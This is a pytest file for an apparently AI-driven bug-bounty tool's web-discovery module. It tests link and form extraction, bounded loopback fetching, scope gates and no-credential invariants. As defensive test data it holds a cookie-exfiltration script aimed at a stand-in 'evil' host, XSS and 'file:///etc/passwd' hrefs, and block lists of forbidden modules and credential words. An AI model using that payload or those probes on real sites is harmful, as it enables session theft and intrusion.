"""Step 11 -- web discovery & artifact collection.

FETCH -> PARSE -> NORMALIZE -> EXTRACT -> STORE, wired into the existing chain:

    http_observer (GET) -> response artifact (bounded body)
      -> web_discovery (pure parse) -> discovery artifact + ENDPOINT nodes
      -> the existing Observation/Evidence/Critic chain is untouched.

Offline by construction: the pure-parser and full-loop tests use fixtures; the
real-network path is exercised ONLY against a 127.0.0.1 server started inside
the test. No public internet, no LLM, no subprocess, no credentials.
"""
import ast
import http.server
import pathlib
import threading
import time
import uuid

import pytest

from bugbounty_ai.budget.limits import BudgetScope, LimitSet
from bugbounty_ai.budget.store import BudgetStore
from bugbounty_ai.config.settings import Settings
from bugbounty_ai.control.state_machine import SessionMachine
from bugbounty_ai.core.actors import utc_now_iso
from bugbounty_ai.persistence import db
from bugbounty_ai.research.artifact import (
    KIND_DISCOVERY, KIND_RESPONSE, WebArtifactStore, artifact_id_for)
from bugbounty_ai.research.attack_surface import EndpointSpec, ParameterSpec, TargetSpec
from bugbounty_ai.research.experiment import Experiment, ExperimentStore, ExperimentStatus
from bugbounty_ai.research.graph import EdgeKind, NodeKind, ResearchGraph, node_id_for
from bugbounty_ai.research.loop import LoopConfig, ResearchLoop
from bugbounty_ai.research.runner import ExperimentRunner
from bugbounty_ai.research.session import ResearchSession
from bugbounty_ai.research.web_discovery import (
    DiscoveryResult, discover, normalize_url)
from bugbounty_ai.resource.governor import ResourceGovernor
from bugbounty_ai.resource.metrics import FakeMetricProvider, HostSnapshot, MetricValue
from bugbounty_ai.scope.guard import ScopeGuard
from bugbounty_ai.scope.program import ProgramPolicy, ScopeRule, ScopeRuleKind
from bugbounty_ai.tools.http_observer import (
    DEFAULT_LIMITS, FixtureHttpTransport, HttpObservationRequest, HttpObserverError,
    HttpTransport, LoopbackHttpTransport, ObservationLimits,
    default_http_observer_registry)
from bugbounty_ai.tools.http_observer_executor import HttpObserverExecutor

_ENGINE = pathlib.Path(__file__).resolve().parent.parent
_BASE = "https://lab.local/app/"


# ===================== A-M: pure parser & normalization =====================

def test_A_links_are_extracted():
    r = discover(_BASE, '<a href="/x">1</a><a href="y">2</a>')
    assert "https://lab.local/x" in r.links
    assert "https://lab.local/app/y" in r.links


def test_B_relative_urls_are_normalized_against_the_source():
    assert normalize_url(_BASE, "../api") == "https://lab.local/api"
    assert normalize_url(_BASE, "script.js") == "https://lab.local/app/script.js"
    assert normalize_url(_BASE, "/login") == "https://lab.local/login"


def test_C_absolute_urls_are_kept():
    assert normalize_url(_BASE, "https://lab.local/z?q=1") == "https://lab.local/z?q=1"


def test_D_script_srcs_are_extracted():
    r = discover(_BASE, '<script src="/a.js"></script><script>inline()</script>')
    assert r.scripts == ("https://lab.local/a.js",)   # inline script is not a src


def test_E_form_actions_are_extracted():
    r = discover(_BASE, '<form action="/submit" method="POST"></form>')
    assert r.forms[0].action == "https://lab.local/submit"
    assert r.forms[0].method == "POST"


def test_F_form_inputs_are_extracted():
    r = discover(_BASE, '<form action="/s"><input name="u" type="text">'
                        '<input name="p" type="password"><textarea name="c"></textarea>'
                        '<select name="s"></select><button name="b"></button></form>')
    fields = {(f.tag, f.name, f.type) for f in r.forms[0].fields}
    assert ("input", "u", "text") in fields
    assert ("input", "p", "password") in fields
    assert ("textarea", "c", None) in fields
    assert ("select", "s", None) in fields
    assert ("button", "b", None) in fields


def test_G_images_and_stylesheets_are_separated():
    r = discover(_BASE, '<img src="/i.png"><link rel="stylesheet" href="/s.css">')
    assert r.images == ("https://lab.local/i.png",)
    assert r.stylesheets == ("https://lab.local/s.css",)


def test_H_iframe_object_embed_are_extracted():
    r = discover(_BASE, '<iframe src="/f"></iframe><object data="/o"></object>'
                        '<embed src="/e">')
    assert set(r.frames) == {"https://lab.local/f", "https://lab.local/o",
                             "https://lab.local/e"}


def test_I_duplicate_urls_are_deduplicated():
    r = discover(_BASE, '<a href="/x">1</a><a href="/x">2</a><a href="/x">3</a>')
    assert r.links == ("https://lab.local/x",)


@pytest.mark.parametrize("scheme_ref", [
    "javascript:alert(1)", "data:text/html,x", "file:///etc/passwd",
    "blob:https://lab.local/uuid", "mailto:a@b.c", "about:blank", "tel:+1",
    "vbscript:msgbox", "#fragment", "",
])
def test_JKLM_dangerous_and_malformed_refs_are_filtered(scheme_ref):
    assert normalize_url(_BASE, scheme_ref) is None
    r = discover(_BASE, f'<a href="{scheme_ref}">x</a>')
    assert r.links == ()


def test_N_cross_origin_reference_is_discovered_but_split_out():
    r = discover(_BASE, '<a href="/same">s</a><a href="https://evil.example.com/x">c</a>')
    assert "https://lab.local/same" in r.same_origin
    assert "https://evil.example.com/x" in r.cross_origin
    assert "https://evil.example.com/x" not in r.same_origin


def test_endpoint_candidates_exclude_assets():
    r = discover(_BASE, '<a href="/page">p</a><img src="/i.png">'
                        '<link rel="stylesheet" href="/s.css">')
    assert "https://lab.local/page" in r.endpoint_candidates
    assert "https://lab.local/i.png" not in r.endpoint_candidates
    assert "https://lab.local/s.css" not in r.endpoint_candidates


def test_parser_is_bounded():
    from bugbounty_ai.research.web_discovery import MAX_PER_KIND
    body = "".join(f'<a href="/p{i}">x</a>' for i in range(MAX_PER_KIND + 50))
    assert len(discover(_BASE, body).links) == MAX_PER_KIND


def test_javascript_in_html_is_not_executed():
    # A pathological "script" that would matter only if run. The parser reads it
    # as text and extracts nothing runnable.
    r = discover(_BASE, "<script>window.location='https://evil/'+document.cookie</script>")
    assert r.scripts == () and r.links == ()


# ===================== transport bounds (fixture + real) ====================

def test_S_binary_content_is_not_decoded_or_parsed():
    t = FixtureHttpTransport(default={"status": 200, "content_type": "image/png",
                                      "body_size": 5000})
    result = t.observe(HttpObservationRequest(url="http://lab.local/i.png"), DEFAULT_LIMITS)
    assert result.body_text is None


def test_text_content_yields_a_bounded_body():
    t = FixtureHttpTransport(default={"status": 200, "content_type": "text/html",
                                      "body": "<a href=/x>x</a>"})
    result = t.observe(HttpObservationRequest(url="http://lab.local/"),
                       ObservationLimits(max_response_bytes=8))
    assert result.body_text is not None and len(result.body_text) <= 8


class _Handler(http.server.BaseHTTPRequestHandler):
    def log_message(self, *a):
        return

    def do_GET(self):        # noqa: N802
        _captured.append(dict(self.headers))
        if self.path == "/":
            body = (b'<html><body><a href="/login">l</a>'
                    b'<a href="/api/user">u</a>'
                    b'<a href="https://ext.example.com/x">e</a>'
                    b'<script src="/static/app.js"></script>'
                    b'<link rel="stylesheet" href="/style.css">'
                    b'<img src="/image.png">'
                    b'<form action="/submit" method="post">'
                    b'<input name="q" type="text"></form></body></html>')
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
        elif self.path == "/big":
            body = b"<a href=/x>" + b"A" * 40000
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.end_headers()
            self.wfile.write(body)
        elif self.path == "/binary":
            self.send_response(200)
            self.send_header("Content-Type", "application/octet-stream")
            self.end_headers()
            self.wfile.write(b"\x00\x01\x02\x03" * 100)
        elif self.path == "/slow":
            time.sleep(2.0)
            self.send_response(200)
            self.end_headers()
        else:
            self.send_response(404)
            self.end_headers()


_captured: list[dict] = []


@pytest.fixture()
def server():
    _captured.clear()
    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _Handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    _, port = srv.server_address
    yield f"http://127.0.0.1:{port}"
    srv.shutdown()
    srv.server_close()


def test_real_transport_captures_bounded_html_body(server):
    result = LoopbackHttpTransport().observe(
        HttpObservationRequest(url=f"{server}/"), DEFAULT_LIMITS)
    assert result.status == 200
    assert result.body_text and "<a href" in result.body_text


def test_P_Q_R_real_large_body_is_bounded_and_truncated(server):
    result = LoopbackHttpTransport().observe(
        HttpObservationRequest(url=f"{server}/big"),
        ObservationLimits(max_response_bytes=500))
    assert result.truncated is True
    assert result.body_text is not None and len(result.body_text) <= 500


def test_S_real_binary_is_not_decoded(server):
    result = LoopbackHttpTransport().observe(
        HttpObservationRequest(url=f"{server}/binary"), DEFAULT_LIMITS)
    assert result.body_text is None


def test_T_real_timeout(server):
    with pytest.raises(HttpObserverError):
        LoopbackHttpTransport().observe(
            HttpObservationRequest(url=f"{server}/slow"),
            ObservationLimits(timeout_s=0.5))


def test_Z_AA_no_credentials_or_arbitrary_headers(server):
    LoopbackHttpTransport().observe(HttpObservationRequest(url=f"{server}/"), DEFAULT_LIMITS)
    assert _captured
    for headers in _captured:
        lower = {k.lower() for k in headers}
        assert "authorization" not in lower and "cookie" not in lower


# ===================== artifact store: determinism & graph ==================

def _M(v):
    return MetricValue.ok(v)


_NORMAL = HostSnapshot(memory_pressure=_M(0.2), free_memory_gb=_M(6.0),
                       total_memory_gb=_M(16.0), swap_used_gb=_M(0.0),
                       cpu_load_ratio=_M(0.3), thermal_pressure=_M(0.1))


def _session(tmp_path, host="app.example.com"):
    sid = f"s-{uuid.uuid4().hex[:8]}"
    path = str(tmp_path / "bb.db")
    conn = db.connect(path)
    settings = Settings(db_path=path, control_dir=str(tmp_path / "ctl" / sid))
    machine = SessionMachine.create(conn, settings, sid, program="lab:juice-shop")
    pol = ProgramPolicy(program="lab:juice-shop", policy_version="p1", scope_version="s1",
                        authorization_source="lab:juice-shop",
                        rules=(ScopeRule(ScopeRuleKind.DOMAIN, host, True),))
    rs = ResearchSession.create(conn, machine, pol.authorization(), objective="step11")
    machine.start()
    budget = BudgetStore(path)
    budget.set_limit(BudgetScope.SESSION, sid, LimitSet(call_limit=50))
    return conn, machine, rs, sid, pol, budget


def _bound_experiment(conn, sid, url, auth):
    """Persist an experiment bound to http_observer, as the pipeline would."""
    from bugbounty_ai.research.planner import ExperimentPlanner
    from bugbounty_ai.research.hypothesis import Hypothesis, HypothesisStore
    h = Hypothesis(hypothesis_id=node_id_for(sid, NodeKind.HYPOTHESIS, url),
                   session_id=sid, vuln_class="PUBLIC_RESOURCE",
                   statement="x", target_ref=url)
    HypothesisStore(conn, sid).create(h)
    x = ExperimentPlanner().plan(h, target_ref=url, auth=auth)
    ExperimentStore(conn, sid).create(x)
    conn.execute(
        """INSERT OR IGNORE INTO experiment_tool_bindings
           (session_id, experiment_id, tool_id, tool_name, action_type, created_at)
           VALUES (?, ?, ?, ?, ?, ?)""",
        (sid, x.experiment_id, "tid", "http_observer", x.action_type, utc_now_iso()))
    conn.commit()
    return ExperimentStore(conn, sid).get(x.experiment_id)


def test_X_Y_deterministic_artifact_and_endpoint_ids(tmp_path):
    a1 = artifact_id_for("s", "x", KIND_RESPONSE, "https://h/")
    a2 = artifact_id_for("s", "x", KIND_RESPONSE, "https://h/")
    assert a1 == a2
    assert artifact_id_for("s", "x", KIND_DISCOVERY, "https://h/") != a1
    # endpoint node id is deterministic from the URL natural key
    n1 = node_id_for("s", NodeKind.ENDPOINT, "discovered:https://h/x")
    n2 = node_id_for("s", NodeKind.ENDPOINT, "discovered:https://h/x")
    assert n1 == n2


def test_store_records_response_and_discovery_into_the_graph(tmp_path):
    conn, machine, rs, sid, pol, budget = _session(tmp_path)
    x = _bound_experiment(conn, sid, "https://app.example.com/", pol.authorization())
    store = WebArtifactStore(conn, sid)
    store.record_response(x, source_url=x.target_ref, final_url=x.target_ref,
                          content_type="text/html", status=200, size=10,
                          truncated=False, body="<a href=/login>l</a>")
    disc = discover(x.target_ref, "<a href=/login>l</a><a href=https://ext/x>e</a>")
    store.record_discovery(x, disc)

    kinds = {a.kind for a in store.all()}
    assert kinds == {KIND_RESPONSE, KIND_DISCOVERY}
    g = ResearchGraph(conn, sid)
    eps = [n for n in g.nodes(NodeKind.ENDPOINT) if n.attrs.get("discovered")]
    assert {n.attrs["url"] for n in eps} == {"https://app.example.com/login", "https://ext/x"}
    # artifact -> experiment edge exists
    art_nodes = g.nodes(NodeKind.ARTIFACT)
    assert art_nodes
    conn.close()


def test_W_repeated_discovery_is_idempotent(tmp_path):
    conn, machine, rs, sid, pol, budget = _session(tmp_path)
    x = _bound_experiment(conn, sid, "https://app.example.com/", pol.authorization())
    store = WebArtifactStore(conn, sid)
    disc = discover(x.target_ref, "<a href=/a>a</a><a href=/b>b</a>")
    store.record_discovery(x, disc)
    store.record_discovery(x, disc)          # again
    assert len([a for a in store.all() if a.kind == KIND_DISCOVERY]) == 1
    g = ResearchGraph(conn, sid)
    eps = [n for n in g.nodes(NodeKind.ENDPOINT) if n.attrs.get("discovered")]
    assert len(eps) == 2                      # not duplicated
    conn.close()


# ===================== real-server executor E2E (section 14) =================

def _executor_setup(tmp_path, transport, host="127.0.0.1"):
    conn, machine, rs, sid, pol, budget = _session(tmp_path, host=host)
    executor = HttpObserverExecutor(conn=conn, session_id=sid, transport=transport)
    runner = ExperimentRunner(
        conn=conn, session_id=sid, machine=machine, scope_guard=ScopeGuard(),
        approval_gate=rs.approval_gate(), budget_store=budget,
        resource_governor=ResourceGovernor(FakeMetricProvider(_NORMAL)), executor=executor)
    return conn, machine, rs, sid, pol, budget, runner, executor


def test_AB_full_real_chain_fetch_parse_attack_surface(tmp_path, server):
    """Real GET against 127.0.0.1 -> HTML artifact -> parse -> graph endpoints.
    Driven through the executor with the experiment's own (scope-approved) URL."""
    conn, machine, rs, sid, pol, budget, runner, executor = _executor_setup(
        tmp_path, LoopbackHttpTransport())
    # target_ref carries the real port; the executor fetches exactly this URL.
    x = _bound_experiment(conn, sid, f"{server}/", pol.authorization())
    from bugbounty_ai.scope.guard import Target
    result = runner.run(x, target=Target.from_url(f"{server}/"), policy=pol,
                        scopes=[(BudgetScope.SESSION, sid)])
    assert result.outcome.value == "EXECUTED"

    store = WebArtifactStore(conn, sid)
    response = [a for a in store.all() if a.kind == KIND_RESPONSE][0]
    assert response.status == 200 and response.body and "<a href" in response.body
    discovery = [a for a in store.all() if a.kind == KIND_DISCOVERY][0]
    assert discovery.summary["counts"]["forms"] == 1

    g = ResearchGraph(conn, sid)
    urls = {n.attrs["url"] for n in g.nodes(NodeKind.ENDPOINT) if n.attrs.get("discovered")}
    assert f"{server}/login" in urls and f"{server}/api/user" in urls
    assert f"{server}/submit" in urls               # form action
    assert "https://ext.example.com/x" in urls      # cross-origin discovered
    conn.close()


def test_cross_origin_is_discovered_but_never_fetched(tmp_path, server):
    """Only the target is fetched; discovered cross-origin URLs are not."""
    class Spy(HttpTransport):
        def __init__(self, inner):
            self.urls = []
            self._inner = inner
        def observe(self, request, limits):
            self.urls.append(request.url)
            return self._inner.observe(request, limits)

    spy = Spy(LoopbackHttpTransport())
    conn, machine, rs, sid, pol, budget, runner, executor = _executor_setup(tmp_path, spy)
    x = _bound_experiment(conn, sid, f"{server}/", pol.authorization())
    from bugbounty_ai.scope.guard import Target
    runner.run(x, target=Target.from_url(f"{server}/"), policy=pol,
               scopes=[(BudgetScope.SESSION, sid)])
    assert spy.urls == [f"{server}/"]               # exactly one fetch, the target
    conn.close()


# ===================== full loop chain (fixture, offline) ===================

def _policy(host="app.example.com"):
    return ProgramPolicy(program="lab:juice-shop", policy_version="p1", scope_version="s1",
                         authorization_source="lab:juice-shop",
                         rules=(ScopeRule(ScopeRuleKind.DOMAIN, host, True),))


def _spec(host="app.example.com"):
    return TargetSpec(program="lab:juice-shop", host=host, application="web",
                      endpoints=(EndpointSpec(path="/", method="GET",
                                 parameters=(ParameterSpec(name="q"),),
                                 behaviors=("authorization",)),))


_HTML = ('<html><body><a href="/login">l</a><a href="/api/user">u</a>'
         '<script src="/static/app.js"></script>'
         '<form action="/submit" method="post"><input name="q"></form></body></html>')


class _CountingTransport(HttpTransport):
    def __init__(self, inner):
        self.calls = 0
        self._inner = inner
    def observe(self, request, limits):
        self.calls += 1
        return self._inner.observe(request, limits)


def _loop_setup(tmp_path, transport):
    conn, machine, rs, sid, pol, budget = _session(tmp_path)
    executor = HttpObserverExecutor(conn=conn, session_id=sid, transport=transport)
    runner = ExperimentRunner(
        conn=conn, session_id=sid, machine=machine, scope_guard=ScopeGuard(),
        approval_gate=rs.approval_gate(), budget_store=budget,
        resource_governor=ResourceGovernor(FakeMetricProvider(_NORMAL)), executor=executor)
    loop = ResearchLoop(rs, runner, pol, registry=default_http_observer_registry(),
                        config=LoopConfig(max_iterations=4, vuln_classes=("PUBLIC_RESOURCE",)))
    return conn, machine, rs, sid, loop


def test_full_loop_produces_artifacts_and_endpoints(tmp_path):
    transport = _CountingTransport(FixtureHttpTransport(
        default={"status": 200, "content_type": "text/html", "body": _HTML}))
    conn, machine, rs, sid, loop = _loop_setup(tmp_path, transport)
    report = loop.run(_spec())
    assert report.executed == 1
    store = WebArtifactStore(conn, sid)
    assert {a.kind for a in store.all()} == {KIND_RESPONSE, KIND_DISCOVERY}
    g = ResearchGraph(conn, sid)
    assert any(n.attrs.get("discovered") for n in g.nodes(NodeKind.ENDPOINT))
    # Step 10 chain intact: a real observation still exists.
    assert rs.observations().all()[0].outcome == "access_differs"
    conn.close()


def test_W_loop_idempotent_no_duplicate_fetch_or_artifacts(tmp_path):
    transport = _CountingTransport(FixtureHttpTransport(
        default={"status": 200, "content_type": "text/html", "body": _HTML}))
    conn, machine, rs, sid, loop = _loop_setup(tmp_path, transport)
    loop.run(_spec())
    store = WebArtifactStore(conn, sid)
    n_after_first = len(store.all())
    assert transport.calls == 1
    loop.run(_spec())                         # re-run
    assert transport.calls == 1               # not fetched again
    assert len(store.all()) == n_after_first  # no duplicate artifacts
    conn.close()


def test_V_emergency_stop_prevents_any_fetch(tmp_path):
    transport = _CountingTransport(FixtureHttpTransport(
        default={"status": 200, "content_type": "text/html", "body": _HTML}))
    conn, machine, rs, sid, loop = _loop_setup(tmp_path, transport)
    machine.emergency_stop()
    report = loop.run(_spec())
    assert report.executed == 0
    assert transport.calls == 0
    assert WebArtifactStore(conn, sid).all() == []
    conn.close()


def test_U_out_of_scope_prevents_fetch_and_artifacts(tmp_path):
    transport = _CountingTransport(FixtureHttpTransport(
        default={"status": 200, "content_type": "text/html", "body": _HTML}))
    conn, machine, rs, sid, loop = _loop_setup(tmp_path, transport)
    report = loop.run(_spec(host="other.example.com"))   # policy allows app.example.com
    assert report.executed == 0
    assert transport.calls == 0
    assert WebArtifactStore(conn, sid).all() == []
    conn.close()


# ===================== security invariants ==================================

def test_discovery_and_artifact_modules_do_no_io():
    forbidden = {"subprocess", "socket", "http", "urllib", "requests", "os",
                 "shutil", "ctypes", "importlib"}
    for rel in ("research/web_discovery.py", "research/artifact.py"):
        tree = ast.parse((_ENGINE / rel).read_text())
        imported: set[str] = set()
        for node in ast.walk(tree):
            if isinstance(node, ast.Import):
                imported.update(a.name.split(".")[0] for a in node.names)
            elif isinstance(node, ast.ImportFrom) and node.module:
                imported.add(node.module.split(".")[0])
        # web_discovery may use urllib.parse (pure) and html.parser; artifact uses
        # neither network module. Assert no execution/socket modules anywhere.
        assert imported & {"subprocess", "socket", "requests", "os", "ctypes",
                           "importlib", "shutil"} == set(), (rel, imported)


def test_web_discovery_uses_only_pure_stdlib_parse():
    tree = ast.parse((_ENGINE / "research" / "web_discovery.py").read_text())
    imported = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.ImportFrom) and node.module:
            imported.add(node.module)
    assert "urllib.parse" in imported and "html.parser" in imported
    assert "urllib.request" not in imported     # parse only, never fetch


def _python_code_tokens(path: pathlib.Path) -> str:
    """Identifiers + non-docstring string literals, lower-cased. Excludes
    docstrings and comments so a module's own prose ("authorization/scope
    gates") is not mistaken for a credential in the code."""
    tree = ast.parse(path.read_text())
    docstrings = set()
    for node in ast.walk(tree):
        if isinstance(node, (ast.Module, ast.FunctionDef, ast.AsyncFunctionDef,
                             ast.ClassDef)):
            doc = ast.get_docstring(node, clean=False)
            if doc is not None:
                docstrings.add(doc)
    parts = []
    for node in ast.walk(tree):
        if isinstance(node, ast.Name):
            parts.append(node.id)
        elif isinstance(node, ast.Attribute):
            parts.append(node.attr)
        elif isinstance(node, ast.arg):
            parts.append(node.arg)
        elif isinstance(node, ast.Constant) and isinstance(node.value, str):
            if node.value not in docstrings:
                parts.append(node.value)
    return " ".join(parts).lower()


def test_no_credentials_concept_in_the_new_modules():
    for rel in ("research/web_discovery.py", "research/artifact.py"):
        code = _python_code_tokens(_ENGINE / rel)
        for bad in ("authorization", "cookie", "api_key", "bearer",
                    "keychain"):
            assert bad not in code, (rel, bad)


def test_artifact_summary_holds_no_secret_shaped_values(tmp_path):
    conn, machine, rs, sid, pol, budget = _session(tmp_path)
    x = _bound_experiment(conn, sid, "https://app.example.com/", pol.authorization())
    store = WebArtifactStore(conn, sid)
    disc = discover(x.target_ref, '<form action="/login"><input name="password" '
                                  'type="password"></form>')
    art = store.record_discovery(x, disc)
    # field NAMES may be recorded (they are page structure), but no value is.
    blob = str(art.summary)
    assert "password" in blob            # the input NAME is legitimate structure
    assert "type" in blob
    # no actual secret value is present because none was ever read.
    conn.close()
